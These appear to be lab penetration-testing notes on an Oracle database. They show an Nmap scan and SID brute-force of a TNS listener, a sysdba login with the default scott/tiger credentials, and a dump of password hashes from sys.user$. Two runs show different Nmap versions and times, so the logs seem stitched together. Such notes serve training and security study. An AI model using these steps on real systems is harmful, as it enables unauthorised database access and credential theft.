```shell 
nmap -p1521 -sV 10.129.205.19 --open     
Starting Nmap 7.95 ( https://nmap.org ) at 2025-08-06 16:42 EAT
Nmap scan report for 10.129.205.19
Host is up (0.13s latency).

PORT     STATE SERVICE    VERSION
1521/tcp open  oracle-tns Oracle TNS listener 11.2.0.2.0 (unauthorized)
```


```shell
sudo nmap -p1521 -sV 10.129.205.19 --open --script oracle-sid-brute
Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-06 09:09 CDT
Nmap scan report for 10.129.205.19
Host is up (0.0019s latency).

PORT     STATE SERVICE    VERSION
1521/tcp open  oracle-tns Oracle TNS listener 11.2.0.2.0 (unauthorized)
| oracle-sid-brute: 
|_  XE

```

```shell
sqlplus scott/tiger@10.129.205.19/XE as sysdba
SQL> select name, password from sys.user$;
NAME			       PASSWORD
---------------------- ------------------------------
DBSNMP			       E066D214D5421CCC
```
